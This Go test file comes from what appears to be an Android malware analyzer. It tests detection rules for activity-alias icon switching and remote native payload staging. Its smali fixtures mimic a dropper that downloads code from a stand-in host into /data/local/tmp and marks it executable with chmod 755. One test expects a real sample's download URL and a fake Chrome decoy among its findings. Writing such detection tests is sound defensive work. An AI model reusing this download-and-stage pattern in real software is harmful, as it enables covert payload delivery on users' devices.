package pipeline

import (
	"archive/zip"
	"context"
	"io"
	"os"
	"strings"
	"testing"

	"mega-analyzer/pkg/internal/apkloader"
	"mega-analyzer/pkg/internal/apkloader/axml"
	"mega-analyzer/pkg/internal/finding"
	"mega-analyzer/pkg/internal/types"
)

const controlIdentityFixture = `.class public Lapp/Icons;
.super Ljava/lang/Object;
.method public switchIcon()V
new-instance v1, Landroid/content/ComponentName;
const-class v4, Lapp/AliasA;
invoke-direct {v1,p0,v4}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
const/4 v2, 2
const/4 v3, 1
invoke-virtual {v0,v1,v2,v3}, Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V
return-void
.end method`

func TestControlMainAliasesAreNotLauncherEntries(t *testing.T) {
	manifest := strings.ReplaceAll(controlAliasManifest, `<category android:name="android.intent.category.LAUNCHER"/>`, "")
	manifest = strings.ReplaceAll(manifest, `android:name=".AliasA"`, `android:icon="@drawable/alternate" android:name=".AliasA"`)
	for _, tc := range []struct {
		name, src string
		want      bool
	}{
		{"real_component_and_state", controlIdentityFixture, true},
		{"no_constructor", strings.ReplaceAll(controlIdentityFixture, "-><init>(Landroid/content/Context;Ljava/lang/Class;)V", "->unused(Landroid/content/Context;Ljava/lang/Class;)V"), false},
		{"different_component", strings.ReplaceAll(controlIdentityFixture, "Lapp/AliasA;", "Lapp/Other;"), false},
		{"different_receiver", strings.ReplaceAll(controlIdentityFixture, "{v0,v1,v2,v3}", "{v0,v7,v2,v3}"), false},
		{"overwritten_component", strings.ReplaceAll(controlIdentityFixture, "const/4 v2, 2", "const/4 v1, 0\nconst/4 v2, 2"), false},
		{"unknown_state", strings.ReplaceAll(controlIdentityFixture, "const/4 v2, 2", "invoke-static {}, Lapp/State;->read()I\nmove-result v2"), false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r := bankingRegressionResult(manifest)
			controlTestFile(t, r, "Icons.smali", tc.src)
			items := controlTestRules(r)
			if _, ok := items["android.evasion.launcher_alias_switching"]; ok {
				t.Fatal("MAIN alone was called a launcher entry")
			}
			item, ok := items["android.evasion.activity_alias_identity_switching"]
			if ok != tc.want {
				t.Fatalf("identity finding=%v want=%v", ok, tc.want)
			}
			if ok && (item.Kind != finding.KindInventory || item.Severity != "info" || !strings.Contains(item.Description, "does not establish switching between multiple standard LAUNCHER")) {
				t.Fatalf("overstated observation: %+v", item)
			}
		})
	}
}

const controlDownloadFixture = `.class public Lapp/Stage;
.super Ljava/lang/Object;
.method public fetch()V
const-string v0, "https://example.test/native/"
invoke-virtual {p0,v0}, Lapp/Stage;->stage(Ljava/lang/String;)Z
return-void
.end method
.method public stage(Ljava/lang/String;)Z
const-string v0, "/data/local/tmp/agent"
invoke-virtual {p0,p1,v0}, Lapp/Stage;->download(Ljava/lang/String;Ljava/lang/String;)Z
const-string v1, "chmod 755 /data/local/tmp/agent"
invoke-virtual {p0,v1}, Lapp/Stage;->command(Ljava/lang/String;)Z
const/4 v0, 1
return v0
.end method
.method public download(Ljava/lang/String;Ljava/lang/String;)Z
new-instance v0, Ljava/net/URL;
invoke-direct {v0,p1}, Ljava/net/URL;-><init>(Ljava/lang/String;)V
invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
move-result-object v1
invoke-virtual {v1}, Ljava/net/URLConnection;->getInputStream()Ljava/io/InputStream;
move-result-object v2
new-instance v3, Ljava/io/FileOutputStream;
invoke-direct {v3,p2}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
invoke-static {v2,v3}, Lapp/Copy;->copy(Ljava/io/InputStream;Ljava/io/OutputStream;)J
const/4 v0, 1
return v0
.end method
.method public command(Ljava/lang/String;)Z
const/4 v0, 1
return v0
.end method`

func TestControlDownloadStagingRequiresLinkedCallsAndSameTarget(t *testing.T) {
	for _, tc := range []struct {
		name, src, severity string
		want                bool
	}{
		{"call_chain", controlDownloadFixture, "high", true},
		{"no_stream", strings.ReplaceAll(controlDownloadFixture, "->getInputStream()", "->getContent()"), "", false},
		{"wrong_stream_register", strings.ReplaceAll(controlDownloadFixture, "{v2,v3}, Lapp/Copy;", "{v5,v3}, Lapp/Copy;"), "", false},
		{"no_output", strings.ReplaceAll(controlDownloadFixture, "Ljava/io/FileOutputStream;-><init>", "Ljava/io/StringWriter;-><init>"), "", false},
		{"wrong_output_register", strings.ReplaceAll(controlDownloadFixture, "{v2,v3}, Lapp/Copy;", "{v2,v7}, Lapp/Copy;"), "", false},
		{"different_chmod_target", strings.ReplaceAll(controlDownloadFixture, "chmod 755 /data/local/tmp/agent", "chmod 755 /data/local/tmp/other"), "", false},
		{"not_executable", strings.ReplaceAll(controlDownloadFixture, "chmod 755", "chmod 600"), "", false},
		{"different_download_target", strings.ReplaceAll(controlDownloadFixture, "->download(Ljava/lang/String;Ljava/lang/String;)Z\nconst-string", "->other(Ljava/lang/String;Ljava/lang/String;)Z\nconst-string"), "", false},
		{"different_origin_target", strings.ReplaceAll(controlDownloadFixture, "->stage(Ljava/lang/String;)Z", "->other(Ljava/lang/String;)Z"), "", false},
		{"endpoint_not_passed_to_stage", strings.ReplaceAll(controlDownloadFixture, "{p0,v0}, Lapp/Stage;->stage", "{p0,v7}, Lapp/Stage;->stage"), "high", true},
		{"ambiguous_endpoint", strings.ReplaceAll(strings.ReplaceAll(controlDownloadFixture, "{p0,v0}, Lapp/Stage;->stage", "{p0,v7}, Lapp/Stage;->stage"), "return-void\n.end method\n.method public stage", "const-string v9, \"https://other.test/payload\"\nreturn-void\n.end method\n.method public stage"), "", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r := types.NewAnalysisResult("")
			controlTestFile(t, r, "Stage.smali", tc.src)
			item, ok := controlTestRules(r)["android.dropper.remote_native_payload_staging"]
			if ok != tc.want {
				t.Fatalf("download finding=%v want=%v: %+v", ok, tc.want, item)
			}
			if ok && (item.Severity != tc.severity || len(item.Evidence) < 5 || item.Explanation == nil || item.Kind != finding.KindMalware || item.Explanation.Status != "heuristic") {
				t.Fatalf("direct URL-linked staging evidence/severity mismatch: kind=%s severity=%s evidence=%d explanation=%+v", item.Kind, item.Severity, len(item.Evidence), item.Explanation)
			}
			if tc.name == "endpoint_not_passed_to_stage" && !strings.Contains(item.Description, "argument-level association") {
				t.Fatalf("unresolved endpoint attribution must remain explicit: %s", item.Description)
			}
		})
	}
}

func TestLocalAPKRound3ControlEvidence(t *testing.T) {
	const sample = "../../../viruses/ecdd92123fbe0f566c88b94965e26203c9fd99ef62c9316beede94f212cd0c25.apk"
	z, err := zip.OpenReader(sample)
	if os.IsNotExist(err) {
		t.Skip("local fixture unavailable")
	}
	if err != nil {
		t.Fatal(err)
	}
	defer z.Close()
	r := types.NewAnalysisResult("")
	for _, e := range z.File {
		if e.Name != "AndroidManifest.xml" && e.Name != "classes2.dex" {
			continue
		}
		reader, err := e.Open()
		if err != nil {
			t.Fatal(err)
		}
		data, err := io.ReadAll(io.LimitReader(reader, 32<<20))
		reader.Close()
		if err != nil {
			t.Fatal(err)
		}
		if e.Name == "AndroidManifest.xml" {
			manifest, err := axml.Decode(data)
			if err != nil {
				t.Fatal(err)
			}
			r.Files[e.Name] = &types.FileAnalysis{Path: e.Name, XMLData: &types.XMLAnalysis{ManifestSource: string(manifest.XMLBytes)}}
			continue
		}
		p, err := apkloader.ParseDEXLazy(context.Background(), data)
		if err != nil {
			t.Fatal(err)
		}
		defer p.Close()
		for _, name := range []string{"Lcom/tool/move/good/service/modules/setup/a3;", "Lcom/tool/move/good/service/modules/a7;", "Lcom/tool/move/good/rbrbhutzqr;"} {
			c := p.FindClassByName(name)
			if c == nil {
				t.Fatal("sample class missing", name)
			}
			path := "smali/" + strings.Trim(name, "L;") + ".smali"
			controlTestFile(t, r, path, string(apkloader.GenerateSmaliClass(c, p)))
		}
	}
	items := controlTestRules(r)
	alias, ok := items["android.evasion.activity_alias_identity_switching"]
	if !ok {
		t.Fatal("actual non-launcher alias switching evidence missing")
	}
	if alias.Kind != finding.KindMalware || alias.Severity != "high" {
		t.Fatalf("large hidden Chrome decoy identity set should be high: %+v", alias)
	}
	aliasEvidence := ""
	for _, evidence := range alias.Evidence {
		aliasEvidence += evidence.Snippet + "\n"
	}
	if !strings.Contains(aliasEvidence, "MAIN activity aliases") || !strings.Contains(aliasEvidence, "Chrome") {
		t.Fatalf("high alias evidence must identify the alias set and decoy label: %s", aliasEvidence)
	}
	if _, ok := items["android.evasion.launcher_alias_switching"]; ok {
		t.Fatal("sample aliases lack standard LAUNCHER; do not invent launcher visibility")
	}
	item, ok := items["android.dropper.remote_native_payload_staging"]
	if !ok {
		t.Fatal("actual downloader/staging chain missing")
	}
	if item.Severity != "high" {
		t.Fatalf("resolved remote-stream staging and chmod should be high: %+v", item)
	}
	text := item.Description
	for _, e := range item.Evidence {
		text += "\n" + e.Snippet
	}
	if !strings.Contains(text, "https://rathat.me/lib/") || !strings.Contains(text, "resolved destination=/data/local/tmp/local-service") {
		t.Fatalf("lost real source/destination: %s", text)
	}
	if strings.Contains(text, "destination=/data/local/tmp/frpc") {
		t.Fatal("cache filename was mistaken for remote payload destination")
	}
	t.Log("verified h3 -> d1 -> d2 local-service download candidate and MAIN alias switching; launcher visibility is unproven")
}
